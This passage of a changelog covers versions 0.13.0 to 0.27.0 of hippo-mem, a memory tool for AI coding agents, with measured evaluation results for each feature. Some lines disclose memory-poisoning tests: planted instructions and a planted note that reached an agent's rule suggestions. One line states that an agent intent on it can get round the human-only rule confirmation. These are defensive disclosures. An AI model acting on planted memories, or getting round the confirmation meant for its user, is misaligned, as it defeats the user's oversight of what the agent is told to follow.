- A needed memory of 1,200 characters or more is only named at 27% of the long messages, so the
  agent has to ask for it.

## 0.27.0

If you use nothing new here and `capture` is off, your agent gets the same recall and hook
replies as with 0.26.0, except for the first `recall` of a session and what is saved when you
ask to remember something (both under Changed).

### Added

- **`hippo-mem setup` without a name** finds the agents on this computer, shows what it
  would change and asks once. **`hippo-mem uninstall`** takes hippo-mem out of every
  agent, entries of earlier versions included, and says what stays; `--data` also deletes
  the memories and models, after a typed yes. **`hippo-mem demo`** shows what it does on
  a throwaway store, with no download.
- **Six more agents:** OpenCode, Windsurf (Devin), Antigravity, Kiro, Amp and Qwen Code.
  Recall on every prompt in Kiro's CLI (V3) and Qwen Code, through the tools in the others.
  **None of the six was run**: setup follows each vendor's documentation and was tested on
  the config files ([agents](docs/agents.md)).
- **A Claude Code plugin**: `/plugin marketplace add Kaiz3n-M/hippo-mem`, then
  `/plugin install hippo-mem@hippo-mem`. It needs the program on `PATH`, and gives way
  to what `setup` installed. Tried in a few real sessions on a Mac, loaded from a folder; the
  two install commands were not.
- **`<private>…</private>`**: what stands between the tags in a message, a note or an
  import is not saved, not searched with and not sent to a model hippo-mem calls. Your agent
  and its provider still see it ([private parts](docs/cli.md#private-parts)).
- **`hippo-mem never <word>`**: nothing that names a listed word or phrase is stored,
  whichever way it comes. It matches words, not meanings. The list stays on your computer
  and is not sent to the capture model ([never save](docs/cli.md#never-save)).
- **`hippo-mem history`** shows the values a fact had, with their days and how each was
  saved. **`hippo-mem show <id>`** shows all that is known about one memory.
  **`recall --as-of 2026-03-01`** and `list --as-of` answer from what hippo-mem held on
  that day, which is not the same as what was true on it
  ([history](docs/cli.md#history-and-the-past)).
- **`hippo-mem sessions`** lists and searches past Claude Code sessions on your computer.
  Nothing is read or indexed until you run it. It ranks by words: asked in words that were
  not said, it found the right exchange among the first five for 7 of 22 questions
  ([past sessions](docs/how-it-works.md#search-of-past-sessions)). With
  `HIPPO_SESSIONS_HINT=1` the prompt hook tells the agent about it when you ask about an
  earlier session.
- **`remember --path "src/api/**"`** ties a memory to files. It is shown as
  `(only for src/api/**)` wherever it appears. In Claude Code it is offered when
  the agent edits one of them, and then left out of the session's opening brief
  ([memories for some files](docs/cli.md#memories-for-some-files)).
- **`recall --all-projects`** searches every project's memories and yours.
- **`--json`** on `recall`, `list`, `show`, `history`, `stats`, `doctor` and `remember`
  ([fields](docs/cli.md#json-output)).
- **`export --format markdown`**, which `import` takes back, and **`--format skills`**,
  one `SKILL.md` per playbook ([backup and move](docs/cli.md#backup-and-move)).

### Changed

- **The first `recall` after a server starts waits for models that are still loading**,
  at most five seconds, so that it gets the same order as later ones. It does not wait for
  a download.
- "Please remember for this project that X" saves X. Before, it saved "For this project
  that X", and "Remember this for the project: X" as "This for the project: X". "For all my
  projects" makes it yours rather than the project's.
- **Setup edits JSON files in place.** Comments no longer stop it (VS Code, Zed), numbers stay as
  written (`1.10` became `1.1`), empty hook lists stay, and so do fields you added to
  hippo-mem's entry. The backup of a file from before hippo-mem was in it is never overwritten.
- `hippo-mem` alone prints a short overview; a mistyped command gets the nearest one.
  `remember` takes words without quotes where that is safe, and `forget` a key.
- `hippo-mem doctor` ends with a line that says whether anything needs a look. An agent
  you never set up is no longer marked as a fault.
- `hippo-mem setup claude-code` ends with an error while the MCP server is still to be
  registered. Before, it said Done.
- The installer's last line is `Next: hippo-mem setup`.

### Fixed

- With `hippo-mem capture` on: some facts were dropped for their form alone, and are now
  repaired where that is safe. A note you take back later in the same session goes, also
  when the prompt hook had saved it. "Superseded by" marks only the note about the thing that
  moved. These are repairs; a development run held as many facts as before
  ([eval/ahead](eval/ahead/CHECK.md)).
- A server whose database was deleted or replaced while it ran says so. Before, `remember`
  answered "saved" and nothing was kept.
- Setup: instructions files with Windows line ends grew at each run; a link to a file that is
  not there yet was replaced by a file.
- Setup said "removeed", and that it downloads 190 MB; it is about 290 MB.
- `hippo-mem rules` gave a number to remove that was not in its list.
- A command whose output goes to a program that stops reading (`| head`) ends quietly, also on
  Windows. `hippo-mem ui` says where the page probably is when its port is taken.

**Tried in 39 short real Claude Code sessions** (Haiku, on a Mac): private parts reached
no file of hippo-mem's (5 of 5), and no search result or capture request (2 of 2); a note for some files was offered after such an
edit each time, and followed in 2 of the last 3; the sessions hint and the plugin worked.
**Not tried:** the six new agents, and all of this by hand on Linux and Windows, where only
the automated tests run.

**Known limit:** what you type while Claude Code is still working is seen by the prompt hook, but
`capture` and `sessions` do not read it yet.

## 0.26.0

### Changed

- **hippo is now called hippo-mem**, and so is its command: another tool,
  hippo-memory, also installs a `hippo`. **Update, then run `hippo-mem setup`
  once for each agent you use** ([how](README.md#updating-from-hippo)). Setup
  replaces the old hooks and MCP server entry with the new ones. Until then the
  installer leaves a link called `hippo`, so hooks set up before go on working.
- The MCP server is registered as `hippo-mem`, no longer `hippo` or `hippo-mcp`.
  Permission rules for `mcp__hippo__…` need the new name.
- Release files are called `hippo-mem-…`.

**What stays:** memories in `~/.hippo`, the team file `.hippo/memories.jsonl`,
all `HIPPO_…` variables, and `hippo pause` and `hippo resume` typed in a chat.

## 0.25.1

### Fixed

- **Days are your local days, no longer UTC days.** In the evening west of Greenwich
  hippo dated new memories tomorrow, in the morning east of it yesterday. With
  `hippo capture` on, a changed value then read "Until (tomorrow): (the former value)",
  and in a replay of six such questions, three times each, an agent asked the same
  evening gave the former value as the present one in 6 of 18 answers; with today's day there it was none of 18.
  The model that reads a session is now told the local day too, from which it works out
  "tomorrow".

  This holds for every day hippo shows, for "yesterday" or "last week" in a question, for
  `--expires 2026-12-31` (to the end of that day where you are) and for the daily limit of
  model calls. `hippo pause` gives the local hour. The zone is the computer's, or `TZ`.
  With UTC as the zone nothing changes.

  **What stays:** the store, exports and the team file, which hold times and not days. Days
  already written into a memory's text are not corrected
  ([details](docs/how-it-works.md#which-day-it-is)).

## 0.25.0

### Changed

- **With `hippo capture` on, facts from files and logs are kept too.** Capture reads
  what was said and is sent no file contents and no output, so what the agent only met
  there was often lost. Now the agent is asked every few messages to save that, and only
  that; not when it opened nothing. In a blind test with ten small written projects 81%
  of such facts were stored, up from 46%, and 88% of 144 later questions were answered
  right, up from 77% (95% range of the gain: 3 to 17 points) and from 73% with capture off.

  **What it costs:** work and reading together 10% more than with capture alone and 24%
  more than with capture off, at list price; 19% more steps. **What it does not do:** 3 in
  10 facts from logs are still lost. One model as the agent (Haiku 5.5), short sessions,
  English ([eval/light](eval/light/BLIND.md)).

  Nothing changes with capture off, or in agents whose sessions capture does not read.
  `HIPPO_NO_LOOK_BACK=1` turns this look back off as well.

### Corrected

- 0.24.0's notes said that with capture on about a third of the memories are double.
  That came from an agent made to save after every exchange. In real Claude Code
  sessions it was 2 to 3%, and 5% with the new look back.

## 0.24.0

### Added

- **`hippo capture`: sessions are read when they are over. Off by default.** Most
  facts are said in passing and nobody saves them. After `hippo capture on` a
  model reads each Claude Code session when it ends or before it is compacted,
  and hippo saves the lasting facts: hosts, limits, decisions, who does what.
  By default that is Haiku through your own Claude plan (`claude -p`); an API key or a local
  model works too, but only Haiku was put to the blind test.

  **What is sent:** your messages and the assistant's, the start (160 characters) of
  each command, file path, web address or search used, and up to 40 stored
  memories, your personal ones too. Not file contents or command output, unless
  quoted in the talk. Recognised secrets are masked. Nothing is sent
  while capture is off, nor what was said during `hippo pause`.

  **What it costs:** in the test one call and about 16,000 tokens a session ($0.006 at
  list price), counted against your plan. It stops when 80% of a plan limit is
  used and catches up later.

  In a blind test with 30 written sessions, 87% of 145 questions about them were
  answered right, against 72% with an agent that saves by itself (95% range of the
  gain: 7 to 23 points) and 1% with the hooks alone. No secret and no planted
  instruction was kept (of 18 and 35). Its faults: 3.8% of its memories were
  wrong, 4.3% outdated, 14% needless or double, and one statement that had been taken
  back was kept. Together with an agent that saves, about a third of the memories
  are double, as many as with that agent alone. Real sessions were not measured
  ([eval/capture2](eval/capture2/README.md)).

  **While capture is on, hippo does not ask the agent to look back** (new in 0.23.0):
  both go through the same talk, and the look back makes the work dearer. (Sessions
  of other agents, such as Codex, are not read, and those agents are asked as before.) Each
  passed its own blind test, this combination was not put to one. Facts that the agent only met
  in a file or log and never mentioned are then kept only if it saves them unasked. In
  a trial on development material an agent that saves by the instructions of 0.23.0
  doubled many of its own notes: 38% of all, 21% with the older instructions.

  `hippo capture status` shows what each reading saved, `hippo capture undo` takes
  one back, `hippo capture off` stops it.

### Fixed

- "Cut the error-tracking plan to 7 seats" was read as a proposal, so a save under
  the same key did not replace the old number.

## 0.23.0

### Added

- **More of what you say in passing is kept.** Until now the agent saved what
  was announced as important and let the rest go. Now hippo's instructions have
  it go through what you say fact by fact, asides included, and through what it
  meets in files and logs and would have to search for again. And every few
  messages it is asked to **look back** and save what it missed (Claude Code;
  Codex has the hook too, not tested). hippo itself still calls no model.

  In a blind test Claude Code (Haiku 5.5) worked in 16 small repositories for
  two sessions each. Asked six weeks later in a new session, with the files at
  hand, it answered **86% of 120 questions right, up from 33%** (95% range of the
  gain: 44 to 63 points). On written conversations without files: 86% instead of
  65% of 153 questions; on finished notes 89% instead of 82% of 310. When
  nothing was stored it said so as often as before
  ([eval/save](eval/save/README.md)).

  **What it costs.** The work itself cost **29% more** and took 24% more steps;
  with the later questions counted in it was 16% more. A later session starts
  with about 1,000 tokens more.

  **More is stored that you will not need**: in the conversations 19.1% of saves
  mattered for one task only or were wrong, up from 9.8%. In the real sessions it
  was 14.6%, and a third of the notes said what the files say too. There 3.3
  outdated notes for every 100 facts were left standing, up from none.

  **`HIPPO_NO_LOOK_BACK=1`** turns the look back off. It stays away by itself
  from sessions of questions only, and for the rest of a session in which you
  paused saving or said not to save something, in a message or a question dialog.

  The test compared with 0.19.1, with one model and sessions of five messages in
  English. The bars were fixed before the test's material was written; two of them and
  the sample had been changed before that, after development figures were seen: the
  one for needless saves from 22 to 25 in 100, and the one for outdated facts was split
  in two. The price held its bar of 30% by one point.

- **What was so before can be found.** `recall` says beside a memory what it
  replaced and until when, the prompt hook does when you ask about the past. A
  memory past its `expires` date is shown apart, as ended, never as current.

### Changed

- **A key alone no longer replaces a memory** when the new text is only a
  proposal, or is about another person on another weekday, or about another
  absence. Both are kept, and the reply says how to replace the old one anyway.
- The reply to a save points to an older memory only when the two are likely
  about the same thing.
- The session brief says a thing once: of notes that repeat each other the newest
  comes first, the others last.

### Fixed

- "X no longer runs on Y" and "Rhys has taken over X from Tamsin" were not read
  as changes, so the outdated note was not pointed out.

## 0.22.0

### Added

- **Questions that need two memories.** "Who should look at the failing
  alarm?" needs "the alarm pages only Tobias" and "Tobias is away in May", and the
  question names neither Tobias nor his leave. In a `recall` reply the best match
  now brings along up to two memories that share its rare words, above all names.
  In a blind test with 259 such questions right answers rose from 48.3% to 60.0%
  (95% range of the gain: 7.7 to 16.0 points); wrong ones stayed at 13%. Replies
  are no longer and no slower, and the prompt hook adds what it added before
  ([eval/hops](eval/hops/README.md)).

  Four in ten of these questions are still not answered right. On long chats
  (LoCoMo) nothing was gained: 44 instead of 43 of 142 questions of this kind,
  and 335 instead of 339 of 418 single facts reached the reply. With 10,000 notes
  only the replies were measured, and the gain there may be chance (29 instead of
  23 of 83).

### Changed

- Measured and not shipped: following Claude Code's memory folder by itself. See
  [tried, measured, not shipped](docs/how-it-works.md#tried-measured-not-shipped).

## 0.21.1

### Fixed

- **Importing again keeps to what you decided in hippo.** A note you forgot came
  back when its file said it in other words, and the file's new wording was saved
  beside a note you had corrected, confirmed as a rule or saved yourself. Both
  are now held back and listed with the reason; `--again` saves them. Earlier
  versions had this fault too. In a file with many notes a forgotten one is
  recognised by its place: if the lines were also put in another order it can
  still come back, and a new line in exactly that place is held back as well.

## 0.21.0

### Added

- **hippo speaks while the agent works** (Claude Code 2.1.118 or newer). "Build
  the catalog with `SHOP_PROFILE=web`" matters when the agent runs `make
  catalog`, and no prompt names it. Now hippo looks at each command that changes
  something, each edit and each failure. If one stored note clearly bears on it,
  the agent gets the note with the result and can put things right. On by default;
  `HIPPO_SECOND_LOOK=0` turns it off. **Run `hippo setup claude-code` once after
  updating.**

  In a blind test on 45 new projects with a trap that a stored note warns of,
  the agent (Haiku 5.5) left the damage in 11 sessions, 20 without this. Ordinary
  tasks went as well as before (22 and 23 of 24 done). Tokens rose 6.2%, price
  5.6% ([eval/second](eval/second/README.md)).

  Its limits: the note comes after the command, so it can have a wrong file put
  right, not take back a sent mail. It is mostly silent: the needed note came in
  10 of the 45 sessions. Notes about how to run a command gained nothing (2 of 13
  either way). After ordinary commands and edits a note came 5.7% of the time.
  A silent call took 0.2 ms at the median, but about one in four needs a search
  of some 22 ms, more on a busy computer. The test ran against 0.19.0, with one
  model and about 310 notes. Commands and their output are only searched with,
  never stored.

### Fixed

- `install.sh` now does try again when GitHub's download server fails. The
  retry in 0.20.0 did not cover the form in which that error usually arrives.
- After `hippo pause` or `hippo resume` a running session could be told of it
  with every prompt instead of once, mostly on Linux.

## 0.20.1

### Fixed

- **Importing notes again keeps up with your files.** When a note changed in
  `CLAUDE.md`, `AGENTS.md`, Claude Code's memory folder or your Markdown notes,
  `hippo import` added the new version and left the old one in use. The new one
  now takes its place, and the old one stays in the history. Notes that are gone
  from their file are listed, and removed for good only with `--prune` or when
  you type yes. What you saved, edited or confirmed in hippo is left alone, and a
  missing or empty folder never counts as deleted. A short line that both moved
  and changed may be listed as gone, with the new one added beside it.

## 0.20.0

### Added

- **What you decide in a question dialog is no longer lost** (Claude Code).
  When Claude asks you to choose and you answer, hippo now asks it to save the
  answers that later work depends on. In a blind test 59 of 62 such answers were
  stored, 29 of 66 without it; with Haiku 20 of 20 and 0 of 20. **Run
  `hippo setup claude-code` once after updating**; `hippo doctor` tells you if
  the hook is missing ([eval/askonce](eval/askonce/README.md)).

  It stays silent after a pause, "don't save this", "for now", secrets and
  permission questions such as "Should I push it?". That filter **missed its
  limit in the blind test**: it spoke after 8 of 47 permission questions (15%
  allowed) and 5 of 17 answers meant only for the task (1 allowed). Repaired, it
  met the same limits on 432 new questions, a second attempt. The agent stored
  no permission in either case. About a quarter of the stored answers
  were of use only for the task. Sessions with a dialog cost about 10% more. The
  filter knows English only, and one line in `CLAUDE.md` asking for the same
  does about as well (whether that file was loaded was not checked; Haiku stored 17 of 21
  answers with it and 0 of 20 without).

### Fixed

- **`install.sh` no longer installs a file it could not check.** When the
  checksum could not be downloaded, it went on without a word. Now it stops.
- `install.sh` tries again when GitHub's download server fails for a moment.

## 0.19.1

### Changed

- **Stored notes keep up when your agent changes a value.** Move a port or a
  limit, and the note with the old one used to stay behind and mislead the next
  session. When hippo shows memories with your prompt, it now adds one line:
  when you change a value, recall every stored memory that states the old one
  and replace it. In a blind test 13 of 55 such notes were left outdated, down
  from 47. True statements lost when a note was rewritten went from 48% to 29%
  ([eval/line2](eval/line2/README.md)).

  The test had nine limits and **missed three**. Wrong statements were 8.9 per
  100 replaced notes, where we allowed 8 (13.3 without the line). In tasks that
  change no stored value, sessions used 13% more tokens (we allowed 10%) and 1.5
  more tool calls (we allowed 1). The mean price of a session rose 8%. It
  hardly helped with changes that have no value in them, and a reason that may
  no longer hold was repeated as true more often (8 of 37, before 3 of 25).
  All sessions were Claude Code with Haiku 5.5.

### Fixed

- **`HIPPO_THRESHOLD` works in the prompt hook.** It was read on the wrong
  scale there, so raising it changed nothing and even its default value let
  unrelated notes through. A server started before its models were downloaded
  had the same fault. Without the setting nothing changes.
- With `--model`, `--no-model` or `--no-glossary`, the background step of model
  mode that splits long memories now uses them too.

## 0.19.0

### Added

- **Your rules, followed.** Ask your agent to "go through my rules with hippo":
  it reads your stored notes and suggests which are rules. You confirm yours
  with `hippo rules` in a terminal. If you say yes, hippo keeps them in rule
  files that Claude Code reads by itself: `.claude/rules/hippo.local.md` in the
  project, which git ignores, and `rules/hippo.md` in your Claude Code folder.
  Without the files, or with another agent that runs hippo's session hook,
  confirmed rules come first at the start of a session.
  In a blind test with about 300 notes a project, a stored rule was broken in
  27 of 36 sessions with 0.18.1, in 4 of 72 with confirmed rules, and in 3 of
  72 with the same rules written in `CLAUDE.md`
  ([eval/rules](eval/rules/README.md)).
- A confirmed rule that is replaced, changed or deleted leaves the files too.
  `hippo setup claude-code --remove` removes them all; lines you added yourself
  stay.
- `hippo last` and `hippo doctor` say which rules are confirmed and where they
  are written.

### What to know before you use it

- **Sessions cost more once rules are confirmed**: 29% more than with 0.18.1 in
  tasks where a rule applied and 78% more in other small tasks, about the same
  as with the rules in `CLAUDE.md`. If you confirm none, there is only a line at
  the start of a session saying how many notes may be rules
  (`hippo rules --hint off` stops it).
- **The test missed one of its own limits.** In ordinary tasks the last reply
  was 15.6% longer than with `CLAUDE.md`; we had allowed 10%.
- **Only you can confirm, but that is a hurdle, not a wall.** `hippo rules`
  refuses an agent's shell. An agent that means to get round it can, because it
  runs as you.
- **Changed after the blind test, and not covered by it:** if your agent says a
  rule is outdated by a newer one, and that rule had itself replaced an older
  one, `hippo rules` now asks you which holds. In the test two such rules were
  left out without a word.
- If a project's `.claude` is a link, or is your own Claude Code folder, hippo
  writes no rule file for that project. Its rules are given at the start of each
  session instead.
- **Read the list before you confirm.** In development a planted note once got
  into an agent's suggestions; after a change to its instructions none did in 4
  sessions.
- The agent's review was tested with about 300 notes, and was weaker at 1,000.
  The sessions were Claude Code with Haiku 5.5; a model, not a person, did the
  confirming.

## 0.18.1

### Fixed

- **Saves are no longer refused with "database is locked"** when several agents
  write at once on a slow disk. hippo looks for a free moment far more often,
  and waits up to 15 seconds for a save you or your agent asked for. On a
  simulated slow disk with eight writers, 0.18.0 refused 53 of 2,400 saves and
  this version none. An import is a little slower while three others save (12%
  in our test, more than the 10% we had allowed), as they now get their turn
  ([eval/lock](eval/lock/README.md)).
- **`forget` says when a deleted text is still on disk.** When another program
  is reading hippo's database for several seconds, the text could stay in
  `memory.db-wal` for a while, and hippo said nothing. This was so in all
  earlier versions. The command, the tool and the Forget page now tell you, and
  hippo removes it by itself as soon as it can.
- A memory whose cues could not be saved is reported as saved without them, not
  as an error.

## 0.18.0

### Added

- **Forget a subject.** `hippo forget --about "<name>"` and a Forget page in
  `hippo ui` list memories that may be about a customer, a person or a plan,
  with the reason for each; you choose what goes and confirm. In a blind test
  the list had 348 of 359 related memories; searching the page of 0.17.0 for
  the name found 195.
  There can be more than it finds: nothing was missing for 45 of 51 subjects.
  Two of the test's own bars were missed
  ([eval/pick](eval/pick/README.md)).
- **Recall and automatic capture in nine more languages:** Chinese, Japanese,
  Korean, Russian, German, Spanish, Italian, Portuguese and French. In a blind
  test `recall` found the right memory for 460 of 648 questions (380 before),
  and 97 of 204 lasting statements were captured (none before).
- **Fewer unrelated reminders** in Chinese, Korean, German, Spanish, Italian,
  Portuguese and French: on 94 of 1,404 unrelated prompts, down from 1,167.

### Limits of the language work

- In German, Spanish, Italian, Portuguese and French the prompt hook also shows
  the right memory less often: for 82 of 342 questions, where it was 141. The
  agent can still call `recall`.
- Russian and Japanese keep the old prompt hook: in Russian it speaks on every
  prompt, in Japanese hardly ever. French `recall` is no better than before.
- On speed in English it missed its own limit on a busy machine, and passed a
  second check with a limit set beforehand (at most 2 ms slower at the median).
  Answers in English are unchanged.
- A model wrote the tests; no native speaker checked them
  ([eval/lang](eval/lang/README.md)).

## 0.17.3

### Added

- **`hippo pause` and `hippo resume`: a switch for saving.** Typed as a message
  of its own it holds for that session, in agents that run hippo's hooks. In a
  shell it holds for the project, whatever the agent. Meanwhile nothing is
  stored and recall goes on. hippo says so at each session start and when the
  agent tries to save, and `hippo doctor` shows whether saving is paused. In
  our scripted test 0 of 1,220 messages left anything while paused
  ([eval/pause](eval/pause/README.md)).
  **Restart your agents after updating:** an older hippo that is still running
  does not know a pause typed in a session.

### Fixed

- **`hippo last` gave false reasons in larger stores.** With more than 60
  memories without a key, it said "no room" of memories that the session start
  had never looked at. It now says so. Its reasons for playbooks, prompts and
  `recall` no longer claim more than hippo knows, and are sometimes less exact
  for it. Whether a memory was shown was not affected
  ([eval/last](eval/last/README.md)).

### Known problem

- **With hundreds of memories, many saved rules never reach the agent.** We
  measured this on 0.17.1, and it is not mended here. The README's
  [known limits](README.md#known-limits) have the numbers; until then, keep
  the rules that matter most in `CLAUDE.md` or `AGENTS.md` too.

## 0.17.2

- **Fixed:** a request such as "never save anything about my health" or "don't
  save anything from this session" could itself be saved as a memory. hippo now
  leaves that sentence out, in the wordings it recognises. If you have asked
  for this before, look with `hippo list` and `hippo -n global list`, and
  delete what should not be there with `hippo forget <id>`.
- **"Don't save this" still does not always work**, and the README now says so.
  In a [test](eval/hush/README.md) hippo by itself still kept what was to stay
  out in 30 of 169 cases. A first way to follow such requests heard only half
  of them and was left out.

## 0.17.1

- **`hippo last`: what your agent was given.** For when it seems to ignore
  something you told it. `hippo last` lists the memories the latest session in
  this project got, when and how. `hippo last "use pnpm"` lists the five
  memories closest to your words and says of each whether the agent was shown
  it, or why not; you pick the one you meant. `hippo last "#12"` says it for one
  memory. In a [blind test](eval/last/README.md) the right memory was among the
  five in 110 of 112 cases, and nothing it said about any of them was wrong. If none
  of the five is the one, it was probably never saved: hippo doesn't claim to
  know. A first version did, and failed its test.
  hippo keeps ids, times and reasons for this, no text, for at most 7 days. It
  only knows about sessions after this update.
- `hippo tidy --undo` brings a memory back once. After two tidies, or when you
  had saved it again since, it was there twice.
- The README says what to expect in languages other than English.

## 0.17.0

- **`recall` finds more reworded questions in large stores.** Agents save a
  memory with `cues`, other ways to ask for it; the models that order what is
  close to a question now read them too. In a [blind test](eval/cues-read/README.md)
  with 1,000 unrelated memories in the store, the right memory was in the reply
  for 995 of 1,024 questions instead of 976, and 984 of 1,150 were answered right
  instead of 956. In small stores nothing changed that chance does not explain.
  After the update hippo reads old memories that have cues once more in the
  background (about a minute for 1,000, nine for 10,000 on an M3 Pro) while
  `recall` goes on working; the database grows by up to 4 KB a memory.
- **"Let's carry on"** (Claude Code): ask a new session "where were we?" or
  "continue", and hippo quotes what you asked for last time in that work tree
  and branch, and how far the agent got. English, French, Italian and Spanish.
  In a blind test 25 of 32 such sessions went on rightly, against 5 without.
- **Changed under your feet** (Claude Code): when a memory that a running session
  was shown is replaced or forgotten elsewhere (another session, the viewer, the
  command line, a teammate's pull), the next message says so once, old and new,
  in about 70 tokens. In 32 [test sessions](eval/changed/README.md) with a memory
  replaced half way, the agent then used the new value in 27, against 9 without.
  How often this happens in real work is not known.
- **Known mistakes** (still off by default): stops are counted per agent, so a
  subagent's no longer uses up its parent's; the second of two parallel calls is
  stopped too; what you asked for yourself is never refused.

## 0.16.0

- **`recall` follows names.** A memory that shares a rare name with the first
  ones moves up, so a question that needs two or more memories more often gets
  them in one reply of the same length. The tool's description says when to ask
  again. In a [blind test](eval/next16/BLIND.md) with 1,000 unrelated memories
  in the store, 68% of such questions were answered right instead of 60%, and
  no loss was shown on the other kinds.
- **Facts about you, asked in a project.** Your own memories also show when they
  are nearly as close to the question as the project's. More of them were
  answered in that test (90% to 94%), but too few to rule out chance.
- **Corrections.** `replaces` works on your own memories from inside a project,
  and the prompt hook and `remember` point at what may be out of date.
- **`hippo import`** reads agents' instruction files, Claude Code's memory
  folder, Markdown notes, mcp-memory-service, claude-mem and mem0; `--dry-run`
  shows what would be saved. Importing again adds nothing and does not bring
  back what you forgot.
- **`recall` with other wordings takes about 40% less time** on Apple silicon
  (146 to 84 ms in a store of 1,080 memories). On x86-64 it uses FMA and AVX2
  where the processor has them.
- **Known mistakes** (Claude Code, `HIPPO_STOP_MISTAKES=1`, off by default):
  hippo stops a command or edit that went wrong before, once per session, and
  says why. In a blind test with scripted sessions 62 of 96 repeated mistakes
  were avoided, against 30 with 0.15.1; every lesson written into `CLAUDE.md`
  gave 95. *Added after the release:* in real Claude Code sessions, with a
  slightly newer build, it showed no gain (8 of 27 mistakes made again with it,
  7 of 29 without) and stopped 6 calls that were right. We advise leaving it
  off.
- Silent capture no longer keeps "remember: you have…" or "I used the…" as
  preferences. The README says how little it catches on real prompts, and how
  much the agent saves by itself.

## 0.15.1

Fixes only. **If you have used `hippo team init --all`, please update**, and see
the first point.

- **Private memories could reach another repository's team file.** After `hippo
  team init --all` in one repository, a second one in a folder of the same name
  could get memories of the first in its `.hippo` team file (those the hooks
  saved from your messages, just before you opened it). If you have two such
  repositories, look at that file in the second before you push it. Sharing
  everything is paused after this update, because an older store does not say
  for certain which repository it was meant for: run `hippo team init --all`
  again where you want it. Memories already shared stay shared.
- **Two repositories in folders of the same name no longer share a memory, and
  a git worktree has its repository's memory** instead of an empty one. Nothing
  stored is moved. Where an old store mixed two projects, hippo says so once,
  and `hippo project` sorts it.
- **The first minutes.** `recall` no longer says `no memory` while the models are
  still being downloaded: it finds what it can by words, and says so. Downloads
  go on where the last session left them, dead part files are removed, and
  `hippo ui` opens at once.
- Memories saved with this project's name in other capitals, or with spaces
  around it, went where `recall` did not look.
- Importing an old backup no longer replaces newer values.
- A damaged database, or a statement that could not be saved, is reported
  instead of passing in silence. A call that fails inside hippo gets an answer,
  and the next ones work.
- A note can no longer pose as another memory or end the block the hooks add.
- `hippo setup` keeps settings that changed while it ran, and settings files
  that are links.
- **Changed:** a memory holds at most 20,000 characters.

## 0.15.0

- **`recall` takes other wordings of the question.** The agent that asks knows
  that "taking plastic payments" is about a card reader; hippo's small models
  often don't. The new `also` argument is for two to four such wordings, and
  the closest memories are ordered by all of them together. No model is added
  and no extra call is made.
- **`k` up to 10 is only a limit.** Agents often sent `k: 10`, which is the
  default, and lost the closest memories by it. More than 10 is the wide
  search, as before.
- **Naming the project you are in no longer hides your own memories**, and a
  project name that holds nothing is searched as usual, with a line saying so.
- "I/O" in a question is no longer read as being about you.

  Together, on a [new blind set](eval/also/BLIND.md) where an agent wrote each
  call from the tool's own definition, how many of the 320 answerable questions
  a model then answered right:

  | | 0.14.0 | 0.15.0 | mcp-memory-service |
  |---|---:|---:|---:|
  | 80 memories | 93.4% | **95.5%** | 89.7% |
  | with 1,000 unrelated ones | 80.7% | **85.4%** | 73.6% |

  The gain over 0.14.0 is shown for the larger store only. With a stronger
  agent (Claude Sonnet) writing the calls, no gain is shown.
- **What it costs:** a `recall` with other wordings takes about 130 to 140 ms on
  an M3 Pro, where it took about 90 to 100, and the tool's definition is about
  100 tokens longer.

## 0.14.0

- **`recall` finds far more.** When an agent asks, it now gets what matches and
  then the closest other memories, ordered by three small sentence encoders that
  run on your CPU. How many of 320 new questions a model answered right after the
  reply, alone and with 1,000 unrelated memories in the store:

  | questions | build | alone | with 1,000 |
  |---|---|---:|---:|
  | [set D](eval/recall3/README.md) | 0.12.0 | 50% | 50% |
  | | one encoder | 90% | 69% |
  | | mcp-memory-service | 92% | 72% |
  | [set F](eval/encoders3/BLIND.md) | three encoders | 96% | 79% |
  | | mcp-memory-service | 95% | 79% |
  | [set G](eval/whose/BLIND.md) | **this version** | **98%** | **86%** |
  | | mcp-memory-service | 94% | 77% |

  hippo's replies are about half as long as mcp-memory-service's. 0.13.0 searches
  as 0.12.0 did. Sets differ in difficulty, so compare only within one.
- **The agent is told to check what a memory is about** before it answers with it.
  Three encoders without that sentence took another project's fact for yours more
  often (set F), and did not ship.
- **What changes for you:**
  - `recall` no longer says `no memory` when nothing matches: it returns the
    closest memories, and its description tells the agent that they may not
    answer. `HIPPO_STRICT=1` brings the old behaviour back. Hooks and the
    session brief are the same as before.
  - Replies are longer: 291 and 304 tokens on average on set G. On set D, with one
    encoder, 311 and 367, where 0.12.0 took 94 and 226.
  - 167 MB more of models are downloaded once, from this repository's releases, in
    the background. The server takes about 50 to 80 MB more memory than with one
    encoder. `HIPPO_NO_ENCODER=1` turns all this off. An existing database is
    prepared in the background (22 seconds for 1,080 memories on an M3 Pro).
- Personal memories in a reply are named as such, so that the agent does not take
  "her passport runs out in March" for somebody else's.

## 0.13.0

- **"Superseded by" only for the same project or person.** "Flintdock moved
  from MQTT to CoAP" used to mark another project's "sensors … land on an MQTT
  broker" as superseded, and could go before it in the reply. Hippo now reads
  whose fact each memory is, by the names in it and its namespace, and in doubt
  leaves the mark out. On 178 pairs we wrote after the code was frozen: wrong
  marks or moves between different owners 1 of 108, before 94; true changes
  marked 59 of 70, before 63. A project whose repository has another name can
  lose some marks ([results](eval/marks/README.md)).
- **Safe beside another tool called `hippo`** (the npm package hippo-memory
  installs the same command; see
  [docs/agents.md](docs/agents.md#beside-hippo-memory)).
  - Its hooks, when they reach this binary, no longer block your prompt: they
    got exit code 2, which agents read as "block". A command line hippo does not know
    now exits with 1 and one line on stderr saying whose `hippo` this is. At a
    terminal a mistyped command still exits with 2. The same goes for our own
    hooks with a setting they cannot read, such as `HIPPO_THRESHOLD=abc`.
  - `hippo setup … --remove` takes out only what `hippo setup` wrote, for every
    agent. It used to remove any MCP server called `hippo` and Copilot CLI's
    `hooks/hippo.json`, whoever wrote them.
  - `hippo setup` no longer replaces another tool's MCP server called `hippo`:
    it says so and adds ours as `hippo-mcp`. Our Copilot CLI hooks moved to
    `~/.copilot/hooks/hippo-mcp.json`; run `hippo setup copilot` again to move
    them.
  - `hippo doctor` reports another `hippo` on `PATH` and another tool's hooks,
    with what to do.
  - The advice for sharing with a team names our two files instead of
    `git add .hippo`, which would also commit hippo-memory's database.
- **Memories whose version has changed are marked.** "The site runs on React
  18" is shown with `(may be outdated: react in web/package.json is now
  19.1.0, was 18.2.0; check the file)` once the project moves on, in recall,
  the hooks, `hippo tidy` and `hippo ui`. It reads manifests, version files,
  Dockerfiles, compose, CI and Terraform; no model, and the memory is never
  changed. On 20 public repositories, chosen and labelled after the code was
  frozen: 172 of 302 changed versions marked (57%). About 95% of the warnings
  were right; the wrong ones name another file (345 of 360 right by our
  count, 344 by an independent reviewer's, 336 on the strictest reading).
